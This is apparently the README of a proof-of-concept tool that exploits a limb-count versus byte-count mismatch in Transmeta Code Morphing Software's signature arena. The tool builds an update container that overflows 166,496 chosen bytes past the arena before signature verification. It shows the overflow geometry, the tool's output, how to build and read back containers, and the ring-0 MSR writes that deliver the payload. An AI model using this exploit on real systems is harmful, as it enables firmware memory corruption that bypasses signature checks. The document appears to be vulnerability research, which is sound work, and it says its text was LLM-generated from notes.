# Overflowing the signature arena

Code Morphing Software (CMS) allocates each DSA signature component from one 64 KB arena and sizes
the allocation from a limb count in the update header, which the caller chooses. The allocator
compares `cursor + n` against the arena with `n` counted in 32-bit limbs, then advances the cursor
by `4n + 16` bytes, so a count the comparison admits moves the cursor about four times as far, and
the copy behind it lands chosen container bytes past the end of the arena before the signature is
verified ([`update/limb-copy.asm`](../../update/limb-copy.asm)). This program computes that
geometry and builds the container.

## The overflow

With no arguments it prints the geometry of the 166,496-byte overflow run on CMS 4.5.2.

```sh
$ python3 poc/arena-overflow/arena-overflow
```

```text
arena                    65536 bytes
r limb count  +0x38      0
s limb count  +0x3c      58000

first allocation gate    0 vs 65536 limbs
cursor after it          4*0 + 16 = 16 bytes
first copy               0 bytes to arena [16, 16)

second allocation gate   16 + 58000 = 58016 vs 65536 limbs
cursor after it          16 + 4*58000 + 16 = 232032 bytes
second copy              232000 bytes to arena [32, 232032)

admitted                 yes
past the arena           232032 - 65536 = 166496 bytes
chosen bytes past it     166496
container                232192 bytes, 58048 dwords, 192-byte header
```

The two allocations are the two signature components: the first takes `r` limbs from `+0x38`, the
second `s` limbs from `+0x3c`, and each advances the cursor by `4n + 16` bytes while the
comparison that admitted it saw `n` limbs. At `r = 0` and `s = 58,000` the second comparison sees
58,016 against 65,536 and passes, the cursor ends at 232,032, and the 232,000 bytes the second
copy writes start at arena offset 32 and run 166,496 bytes past the end.

## The container

`-o` writes the container; with no `-o` the arithmetic prints. `--fill BYTE` puts one byte in every
component byte, and `--pattern` gives each limb its own destination offset under a `0x5a` top
byte, so a reader can tell their own bytes from CMS's wherever the two turn up together.

```sh
$ python3 poc/arena-overflow/arena-overflow -o overflow.cru --fill 0xa5
```

The geometry table prints first, and the write reports the file and the fill it carries.

```text
container                232192 bytes, 58048 dwords, 192-byte header

wrote                    overflow.cru, 232192 bytes, 58048 dwords
content                  0xa5 in every component byte
```

`--read` parses a container back and recomputes the plan from the file's fields:

```sh
$ python3 poc/arena-overflow/arena-overflow --read overflow.cru
```

```text
file                     overflow.cru, 232192 bytes, 58048 dwords
+0x00  magic                0x795b6151 2036031825  matches 0x795b6151
+0x04  second header word   0x00000000          0
+0x08  header length        0x000000c0        192  bytes
+0x18  packed version       0x00000000          0
+0x38  r limb count         0x00000000          0
+0x3c  s limb count         0x0000e290      58000
declared components      232000 bytes, file [192, 232192)
file length agrees       yes
second copy              232000 bytes to arena [32, 232032)
past the arena           166496 bytes, 166496 of them chosen here
```

Those fields are the ones [the update path](../../update/README.md) publishes, and the two
components are the file's last `4*(r + s)` bytes. Three words a gate reads are left zero — the container's byte length at `+0x0c` and the two
platform gate words — and `--set OFF=VALUE` fills them for a reader who has their offsets. A header that fails a gate is
refused before the allocator runs.

## Delivering it

The container reaches the parser through the update register, from ring 0:

```text
WRMSR 0x80868001   EAX = a virtual address of the container, EDX = its length in dwords
RDMSR 0x80868000   the status code
```

CMS resolves that address through whatever page tables are current, so an ordinary userspace address works and a locked anonymous mapping is enough. A ring-0 read of `0x80868001` hangs an Efficeon TM8000; the status register is `0x80868000`.

**This program issues neither.** It computes the geometry and writes the file you name;
delivery is your step on your platform.

That status read 5 when the pre-authentication chain cleared and the signature was
rejected, 1 when a bignum or DSA invariant failed somewhere in that library, and 20 when a platform gate rejected
the header. The overflow happens on the first of those: the copy precedes the modular
exponentiation, so a container with no valid signature writes its bytes anyway.

## Usage

| flag | what it does |
|---|---|
| `--size BYTES` | pick another distance past the arena; the default is the recorded 166,496 |
| `--limbs N` | declare the limb count directly instead of deriving it from a size |
| `-o FILE` | write the container; without it the arithmetic prints |
| `--read FILE` | read a container back and print its geometry |
| `--r N` | the declared limb count of the first component, which positions the cursor; the default is 0 |
| `--fill BYTE` | fill both components with this byte; the default is `0xa5` |
| `--pattern` | give each limb its own destination offset, under a `0x5a` top byte |
| `--header-length N` | the header length to declare at `+0x08`; the default is 192 |
| `--set OFF=VALUE` | store VALUE as a little-endian dword at header offset OFF; repeatable, and the only way to fill an offset this program does not publish |
| `--selftest` | assert the recorded overflow against this program's geometry |

A name under `/dev`, `/proc` or `/sys` is refused.

[Back to the proofs](../README.md) | [Back to the overview](../../README.md)

## AI disclaimer

LLMs generated this file from project research notes, which is what passes for documentation in this project.
